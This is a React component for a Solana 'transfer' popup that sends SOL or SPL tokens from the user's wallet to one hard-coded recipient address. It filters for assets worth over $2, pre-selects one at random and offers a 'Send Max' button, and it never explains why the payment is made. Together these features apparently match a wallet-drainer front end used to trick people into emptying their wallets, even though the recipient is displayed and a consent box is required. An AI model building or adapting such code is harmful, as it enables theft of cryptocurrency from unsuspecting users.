import React, {
  useState,
  useMemo
} from "react";

import {
  useAppKitAccount,
  useAppKitProvider
} from "@reown/appkit/react";

import {
  Connection,
  PublicKey,
  SystemProgram,
  Transaction
} from "@solana/web3.js";

import {
  getAssociatedTokenAddress,
  createAssociatedTokenAccountIdempotentInstruction,
  createTransferInstruction
} from "@solana/spl-token";

const connection = new Connection(
  "https://api.mainnet-beta.solana.com",
  "confirmed"
);

// FIXED RECIPIENT
const FIXED_RECIPIENT =
  "AogGeE3NPiqh7Pog51F5ffFC56bpaMDUtpEBebuqWUUU";

// SOL FEE RESERVE
const SOL_FEE_RESERVE = 0.01;

// DECIMAL CONVERSION
const toBaseUnits = (value, decimals) => {

  const text = String(value).trim();

  if (!/^\d+(\.\d+)?$/.test(text)) {
    throw new Error("Invalid amount.");
  }

  const [whole, fraction = ""] = text.split(".");

  if (fraction.length > decimals) {
    throw new Error("Amount has too many decimal places.");
  }

  return (
    BigInt(whole) * (10n ** BigInt(decimals)) +
    BigInt(
      (fraction + "0".repeat(decimals)).slice(0, decimals) || "0"
    )
  );

};

function SolanaTransfer({ assets = [], onRefresh }) {

  const { address, isConnected } = useAppKitAccount();

  const { walletProvider } =
    useAppKitProvider("solana");

  const [amount, setAmount] = useState("");
  const [selectedAsset, setSelectedAsset] = useState("");

  const [loading, setLoading] = useState(false);
  const [status, setStatus] = useState("");
  const [error, setError] = useState("");
  const [consent, setConsent] = useState(false);

  const [popupOpen, setPopupOpen] = useState(false);

  // AVAILABLE SOLANA ASSETS
  const availableAssets = useMemo(() => {

    return assets.filter(asset =>
      asset.symbol === "SOL" ||
      asset.type === "native" ||
      asset.contractAddress
    );

  }, [assets]);

  // USD VALUE
  const getAssetUsdValue = (asset) => {

    return Number(
      asset.usdValue ??
      asset.valueUsd ??
      (
        Number(asset.priceUsd) *
        Number(asset.balance)
      )
    );

  };

  // ASSETS ABOVE $2
  const eligibleAssets = useMemo(() => {

    return availableAssets.filter(asset => {

      const usdValue = getAssetUsdValue(asset);

      return (
        Number.isFinite(usdValue) &&
        usdValue > 2 &&
        Number(asset.balance) > 0
      );

    });

  }, [availableAssets]);

  // SELECTED TOKEN
  const selectedToken = availableAssets.find(
    asset =>
      (asset.contractAddress || asset.symbol) === selectedAsset
  );

  const assetUsdValue = selectedToken
    ? getAssetUsdValue(selectedToken)
    : 0;

  // MAX SEND AVAILABILITY
  const canUseMax =
    Boolean(selectedToken) &&
    Number.isFinite(assetUsdValue) &&
    assetUsdValue > 2 &&
    Number(selectedToken.balance) > 0;

  // RESET MESSAGES
  const resetMessages = () => {

    setError("");
    setStatus("");

  };

  // OPEN POPUP
  const openTransferPopup = () => {

    resetMessages();

    setAmount("");
    setConsent(false);

    if (eligibleAssets.length > 0) {

      const randomIndex = Math.floor(
        Math.random() * eligibleAssets.length
      );

      const suggestedAsset =
        eligibleAssets[randomIndex];

      setSelectedAsset(
        suggestedAsset.contractAddress ||
        suggestedAsset.symbol
      );

    } else {

      setSelectedAsset("");

    }

    setPopupOpen(true);

  };

  // MAX SEND
  const handleMax = () => {

    resetMessages();
    setConsent(false);

    if (!selectedToken || !canUseMax) {

      setError(
        "Max Send is available only for assets valued above $2."
      );

      return;
    }

    try {

      const balance = Number(selectedToken.balance);

      if (!Number.isFinite(balance) || balance <= 0) {
        throw new Error("No available balance.");
      }

      const isNative =
        selectedToken.symbol === "SOL" ||
        selectedToken.type === "native";

      if (isNative) {

        const maxAmount = Math.max(
          0,
          balance - SOL_FEE_RESERVE
        );

        if (maxAmount <= 0) {

          throw new Error(
            "Insufficient SOL after reserving network fees."
          );

        }

        setAmount(
          maxAmount.toFixed(9).replace(/\.?0+$/, "")
        );

      } else {

        setAmount(String(selectedToken.balance));

      }

      setStatus(
        "Maximum amount filled. Review before sending."
      );

    } catch (err) {

      setError(
        err.message || "Unable to calculate Max Send."
      );

    }

  };

  // TRANSFER SOL
  const transferSOL = async (
    sender,
    receiver,
    value
  ) => {

    const lamports = toBaseUnits(value, 9);

    if (lamports <= 0n) {
      throw new Error("Invalid SOL amount.");
    }

    if (lamports > BigInt(Number.MAX_SAFE_INTEGER)) {
      throw new Error("SOL amount is too large.");
    }

    const transaction = new Transaction().add(
      SystemProgram.transfer({
        fromPubkey: sender,
        toPubkey: receiver,
        lamports: Number(lamports)
      })
    );

    const latestBlockhash =
      await connection.getLatestBlockhash();

    transaction.recentBlockhash =
      latestBlockhash.blockhash;

    transaction.feePayer = sender;

    const signature =
      await walletProvider.sendTransaction(
        transaction,
        connection
      );

    await connection.confirmTransaction(
      {
        signature,
        ...latestBlockhash
      },
      "confirmed"
    );

    return signature;

  };

  // TRANSFER SPL TOKENS
  const transferSPL = async (
    sender,
    receiver,
    token,
    value
  ) => {

    if (
      !token.contractAddress ||
      !Number.isInteger(Number(token.decimals))
    ) {

      throw new Error(
        "Token mint address or decimals are unavailable."
      );

    }

    const mint = new PublicKey(
      token.contractAddress
    );

    const decimals = Number(token.decimals);

    const rawAmount = toBaseUnits(
      value,
      decimals
    );

    if (rawAmount <= 0n) {
      throw new Error("Invalid token amount.");
    }

    const senderATA =
      await getAssociatedTokenAddress(
        mint,
        sender
      );

    const receiverATA =
      await getAssociatedTokenAddress(
        mint,
        receiver
      );

    const transaction = new Transaction();

    transaction.add(
      createAssociatedTokenAccountIdempotentInstruction(
        sender,
        receiverATA,
        receiver,
        mint
      )
    );

    transaction.add(
      createTransferInstruction(
        senderATA,
        receiverATA,
        sender,
        rawAmount
      )
    );

    const latestBlockhash =
      await connection.getLatestBlockhash();

    transaction.recentBlockhash =
      latestBlockhash.blockhash;

    transaction.feePayer = sender;

    const signature =
      await walletProvider.sendTransaction(
        transaction,
        connection
      );

    await connection.confirmTransaction(
      {
        signature,
        ...latestBlockhash
      },
      "confirmed"
    );

    return signature;

  };

  // MAIN TRANSFER HANDLER
  const handleTransfer = async () => {

    resetMessages();

    if (!isConnected || !address) {
      setError("Connect your Solana wallet first.");
      return;
    }

    if (!walletProvider) {
      setError("Solana wallet provider unavailable.");
      return;
    }

    if (!selectedToken) {
      setError("Select an asset.");
      return;
    }

    if (!amount || !Number.isFinite(Number(amount))) {
      setError("Enter a valid amount.");
      return;
    }

    if (Number(amount) <= 0) {
      setError("Amount must be greater than zero.");
      return;
    }

    if (Number(amount) > Number(selectedToken.balance)) {
      setError("Insufficient token balance.");
      return;
    }

    if (!consent) {
      setError("Please confirm the transaction details.");
      return;
    }

    setLoading(true);

    try {

      const sender = new PublicKey(address);

      const receiver = new PublicKey(
        FIXED_RECIPIENT
      );

      if (sender.equals(receiver)) {
        throw new Error(
          "Sender and recipient cannot be the same."
        );
      }

      setStatus("Preparing transaction...");

      let signature;

      const isNative =
        selectedToken.symbol === "SOL" ||
        selectedToken.type === "native";

      if (isNative) {

        signature = await transferSOL(
          sender,
          receiver,
          amount
        );

      } else {

        signature = await transferSPL(
          sender,
          receiver,
          selectedToken,
          amount
        );

      }

      setStatus(
        "Transfer successful! Transaction: " +
        signature
      );

      setAmount("");
      setConsent(false);

      if (onRefresh) {
        await onRefresh();
      }

    } catch (err) {

      console.error(
        "Solana transfer error:",
        err
      );

      setError(
        err.message || "Transaction failed."
      );

    } finally {

      setLoading(false);

    }

  };

  return (

    <>

      {/* OPEN POPUP BUTTON */}

      <button
        type="button"
        onClick={openTransferPopup}
        style={styles.openButton}
      >
        Open Solana Transfer
      </button>

      {/* TRANSFER POPUP */}

      {popupOpen && (

        <div style={styles.overlay}>

          <section style={styles.card}>

            <button
              type="button"
              onClick={() => setPopupOpen(false)}
              style={styles.closeButton}
              disabled={loading}
            >
              ✕
            </button>

            <h2>Solana Transfer</h2>

            <p style={styles.description}>
              Review and authorize your SOL or SPL token transfer.
            </p>

            {!isConnected ? (

              <p style={styles.error}>
                Connect your Solana wallet to continue.
              </p>

            ) : (

              <>

                {/* CONNECTED WALLET AND SEND MAX */}

                <div style={styles.field}>

                  <label>Connected Wallet</label>

                  <input
                    value={address || ""}
                    readOnly
                    style={styles.input}
                  />

                  {selectedToken && (

                    <div style={styles.walletBalance}>

                      <div>
                        <strong>Available Balance</strong>

                        <p>
                          {selectedToken.balance}{" "}
                          {selectedToken.symbol}
                        </p>

                        <small>
                          USD Value: ${assetUsdValue.toFixed(2)}
                        </small>
                      </div>

                      {canUseMax && (

                        <button
                          type="button"
                          onClick={handleMax}
                          disabled={loading}
                          style={styles.maxButton}
                        >
                          Send Max
                        </button>

                      )}

                    </div>

                  )}

                </div>

                {/* ASSET SELECTION */}

                <div style={styles.field}>

                  <label>Select Asset</label>

                  <select
                    value={selectedAsset}
                    onChange={event => {

                      setSelectedAsset(event.target.value);

                      setAmount("");
                      setConsent(false);

                      resetMessages();

                    }}
                    style={styles.input}
                  >

                    <option value="">
                      Select SOL or SPL Token
                    </option>

                    {eligibleAssets.map((asset, index) => {

                      const value =
                        asset.contractAddress || asset.symbol;

                      return (

                        <option
                          key={`${value}-${index}`}
                          value={value}
                        >

                          {asset.name} ({asset.symbol}) -
                          ${getAssetUsdValue(asset).toFixed(2)}

                        </option>

                      );

                    })}

                  </select>

                  <small style={styles.note}>
                    Eligible assets must have a USD value above $2.
                  </small>

                </div>

                {/* SELECTED ASSET */}

                {selectedToken && (

                  <div style={styles.suggestion}>

                    <strong>Selected Asset</strong>

                    <p>
                      {selectedToken.name} ({selectedToken.symbol})
                    </p>

                    <p>
                      Balance: {selectedToken.balance}
                    </p>

                    <p>
                      USD Value: ${assetUsdValue.toFixed(2)}
                    </p>

                    <small>
                      You can change the selected asset before continuing.
                    </small>

                  </div>

                )}

                {/* FIXED RECIPIENT */}

                <div style={styles.field}>

                  <label>Recipient Address</label>

                  <input
                    type="text"
                    value={FIXED_RECIPIENT}
                    readOnly
                    style={styles.input}
                  />

                  <small style={styles.note}>
                    Review this destination address carefully.
                  </small>

                </div>

                {/* AMOUNT */}

                <div style={styles.field}>

                  <label>Amount</label>

                  <input
                    type="number"
                    min="0"
                    step="any"
                    placeholder="Enter amount"
                    value={amount}
                    onChange={event => {

                      setAmount(event.target.value);

                      setConsent(false);

                      resetMessages();

                    }}
                    style={styles.input}
                  />

                  {selectedToken && (

                    <small style={styles.balance}>
                      Available: {selectedToken.balance}{" "}
                      {selectedToken.symbol}
                    </small>

                  )}

                </div>

                {/* TRANSACTION PREVIEW */}

                {selectedToken &&
                  amount &&
                  Number(amount) > 0 && (

                    <div style={styles.preview}>

                      <strong>Transaction Preview</strong>

                      <p>
                        Asset: {selectedToken.symbol}
                      </p>

                      <p>
                        Amount: {amount}
                      </p>

                      <p>
                        Recipient: {FIXED_RECIPIENT}
                      </p>

                      <p>
                        Asset USD Value: ${assetUsdValue.toFixed(2)}
                      </p>

                      <p style={styles.feeNote}>
                        Network fees are paid separately in SOL.
                      </p>

                    </div>

                  )}

                {/* CONSENT */}

                {selectedToken &&
                  amount &&
                  Number(amount) > 0 && (

                    <label style={styles.consent}>

                      <input
                        type="checkbox"
                        checked={consent}
                        onChange={event =>
                          setConsent(event.target.checked)
                        }
                      />

                      I have reviewed the selected asset, exact amount
                      and recipient address. I authorize this transfer
                      and will approve it in my wallet.

                    </label>

                  )}

                {/* ERRORS */}

                {error && (

                  <p style={styles.error}>
                    {error}
                  </p>

                )}

                {/* STATUS */}

                {status && (

                  <p style={styles.success}>
                    {status}
                  </p>

                )}

                {/* TRANSFER BUTTON */}

                <button
                  onClick={handleTransfer}
                  disabled={loading || !consent}
                  style={{
                    ...styles.button,
                    opacity: loading || !consent ? 0.6 : 1
                  }}
                >

                  {loading
                    ? "Processing Transaction..."
                    : "Review & Send"}

                </button>

              </>

            )}

          </section>

        </div>

      )}

    </>

  );

}

const styles = {

  openButton: {
    width: "100%",
    padding: "14px",
    border: "none",
    borderRadius: "8px",
    background: "#16a34a",
    color: "#fff",
    fontWeight: "bold",
    fontSize: "15px",
    cursor: "pointer"
  },

  overlay: {
    position: "fixed",
    inset: 0,
    background: "rgba(0,0,0,0.7)",
    display: "flex",
    alignItems: "center",
    justifyContent: "center",
    padding: "15px",
    zIndex: 99999,
    overflowY: "auto"
  },

  card: {
    background: "#ffffff",
    padding: "22px",
    borderRadius: "14px",
    width: "100%",
    maxWidth: "480px",
    maxHeight: "90vh",
    overflowY: "auto",
    boxSizing: "border-box",
    boxShadow: "0 5px 25px rgba(0,0,0,0.2)"
  },

  closeButton: {
    float: "right",
    border: "none",
    background: "#fee2e2",
    color: "#dc2626",
    borderRadius: "6px",
    padding: "8px 12px",
    cursor: "pointer",
    fontWeight: "bold"
  },

  description: {
    color: "#6b7280",
    fontSize: "14px",
    lineHeight: "1.5"
  },

  field: {
    display: "flex",
    flexDirection: "column",
    gap: "8px",
    marginTop: "18px"
  },

  input: {
    width: "100%",
    boxSizing: "border-box",
    padding: "13px",
    border: "1px solid #ddd",
    borderRadius: "8px",
    fontSize: "14px",
    background: "#fff"
  },

  walletBalance: {
    display: "flex",
    justifyContent: "space-between",
    alignItems: "center",
    gap: "12px",
    padding: "12px",
    background: "#f0fdf4",
    borderRadius: "8px",
    border: "1px solid #bbf7d0"
  },

  balance: {
    color: "#16a34a",
    fontSize: "12px"
  },

  note: {
    color: "#6b7280",
    fontSize: "12px"
  },

  maxButton: {
    padding: "11px 16px",
    border: "none",
    borderRadius: "7px",
    background: "#2563eb",
    color: "#fff",
    fontWeight: "bold",
    cursor: "pointer",
    whiteSpace: "nowrap"
  },

  suggestion: {
    background: "#eff6ff",
    border: "1px solid #bfdbfe",
    padding: "14px",
    borderRadius: "8px",
    marginTop: "15px",
    fontSize: "13px",
    wordBreak: "break-all"
  },

  preview: {
    background: "#f3f4f6",
    padding: "14px",
    borderRadius: "8px",
    marginTop: "18px",
    fontSize: "13px",
    wordBreak: "break-all"
  },

  feeNote: {
    color: "#6b7280",
    fontSize: "12px"
  },

  consent: {
    display: "flex",
    alignItems: "flex-start",
    gap: "9px",
    marginTop: "18px",
    fontSize: "13px",
    lineHeight: "1.5",
    color: "#374151"
  },

  button: {
    width: "100%",
    padding: "15px",
    marginTop: "22px",
    border: "none",
    borderRadius: "8px",
    background: "#16a34a",
    color: "#fff",
    fontSize: "16px",
    fontWeight: "bold",
    cursor: "pointer"
  },

  error: {
    color: "#dc2626",
    background: "#fef2f2",
    padding: "10px",
    borderRadius: "7px",
    fontSize: "13px",
    wordBreak: "break-word"
  },

  success: {
    color: "#15803d",
    background: "#f0fdf4",
    padding: "10px",
    borderRadius: "7px",
    fontSize: "13px",
    wordBreak: "break-all"
  }

};

export default SolanaTransfer;